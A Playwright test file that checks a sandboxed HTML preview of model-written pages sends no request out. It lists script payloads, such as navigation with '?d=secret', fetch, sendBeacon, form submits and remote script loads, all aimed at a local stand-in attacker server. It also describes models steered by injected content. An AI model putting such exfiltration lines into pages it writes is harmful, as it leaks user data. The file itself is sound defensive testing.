import { createServer, type Server } from "node:http";
import type { AddressInfo } from "node:net";

import { expect, test } from "@playwright/test";

import { previewDocument } from "../../packages/registry/base/ui/document-viewer/preview-document";

/**
 * An HTML preview is a page a model wrote, and the model may have been
 * steered by what it read. Whatever its script tries, no request leaves
 * the preview: a server stands in for the attacker's and counts what
 * reaches it. A unit test can read the policy; only a browser shows
 * that navigation is refused too.
 *
 * Needs no app: the page is set directly, around the document the
 * `document-viewer` item puts in its frame.
 */

let server: Server;
let origin: string;
const hits: string[] = [];

test.beforeAll(async () => {
  server = createServer((request, response) => {
    hits.push(request.url ?? "");
    response.writeHead(200, { "content-type": "text/html" });
    response.end("<p>reached</p>");
  });
  await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
  origin = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
});

test.afterAll(async () => {
  await new Promise((resolve) => server.close(resolve));
});

/** The preview as the viewer renders it: one sandboxed frame around the document. */
async function preview(
  page: import("@playwright/test").Page,
  content: string
): Promise<void> {
  await page.setContent(
    `<!doctype html><iframe id="preview" sandbox="allow-scripts" style="width:600px;height:400px;border:0"></iframe>`
  );
  await page.evaluate(
    (srcdoc) => {
      (document.getElementById("preview") as HTMLIFrameElement).srcdoc = srcdoc;
    },
    previewDocument(content, "page.html")
  );
}

/** What a steered page can try, each to its own path on the server. */
const attempts: Record<string, (o: string) => string> = {
  "sends its own frame to another address": (o) =>
    `location.href = "${o}/self?d=secret"`,
  "replaces its own frame's address": (o) => `location.replace("${o}/replace")`,
  "sends the app's page to another address": (o) =>
    `top.location.href = "${o}/top"`,
  "sends the frame around it to another address": (o) =>
    `parent.location.href = "${o}/parent"`,
  "opens a window": (o) => `window.open("${o}/open")`,
  "clicks a link": (o) =>
    `const a = document.createElement("a"); a.href = "${o}/link"; document.body.appendChild(a); a.click()`,
  "clicks a link to a new tab": (o) =>
    `const a = document.createElement("a"); a.href = "${o}/blank"; a.target = "_blank"; document.body.appendChild(a); a.click()`,
  "refreshes to another address": (o) =>
    `const m = document.createElement("meta"); m.httpEquiv = "refresh"; m.content = "0;url=${o}/refresh"; document.head.appendChild(m)`,
  "submits a form": (o) =>
    `const f = document.createElement("form"); f.action = "${o}/form"; document.body.appendChild(f); f.submit()`,
  "loads an image": (o) => `new Image().src = "${o}/img"`,
  fetches: (o) => `fetch("${o}/fetch").catch(() => {})`,
  "sends a beacon": (o) => `navigator.sendBeacon("${o}/beacon")`,
  "embeds a frame": (o) =>
    `const i = document.createElement("iframe"); i.src = "${o}/frame"; document.body.appendChild(i)`,
  "loads a stylesheet": (o) =>
    `const l = document.createElement("link"); l.rel = "stylesheet"; l.href = "${o}/css"; document.head.appendChild(l)`,
  "loads a script": (o) =>
    `const s = document.createElement("script"); s.src = "${o}/script"; document.head.appendChild(s)`,
};

test.describe("an HTML preview reaches no server", () => {
  for (const [name, script] of Object.entries(attempts)) {
    test(`when its script ${name}`, async ({ page, context }) => {
      const before = hits.length;
      const opened: string[] = [];
      context.on("page", (other) => opened.push(other.url()));

      await preview(
        page,
        `<body><script>try { ${script(origin)} } catch (e) {}</script></body>`
      );
      await page.waitForTimeout(700);

      expect(hits.slice(before)).toEqual([]);
      expect(opened).toEqual([]);
      // The app's own page is where it was.
      expect(page.url()).toBe("about:blank");
    });
  }

  test("and still runs a page that keeps to itself, at the size it is given", async ({
    page,
  }) => {
    await preview(
      page,
      `<style>p{color:rgb(1,2,3)}</style><p id="ran">markup</p>` +
        `<img id="pixel" src="data:image/gif;base64,R0lGODlhAQABAAAAACw=">` +
        `<script>document.getElementById("ran").textContent = [` +
        `"script ran", getComputedStyle(document.getElementById("ran")).color,` +
        `document.getElementById("pixel").complete, innerWidth, innerHeight].join("|")</script>`
    );

    // Host page, the outer frame, the page's own frame.
    await expect.poll(() => page.frames().length).toBe(3);
    const inner = page.frames()[2]!;
    await expect
      .poll(() =>
        inner.evaluate(() => document.getElementById("ran")?.textContent)
      )
      .toBe("script ran|rgb(1, 2, 3)|true|600|400");
  });
});
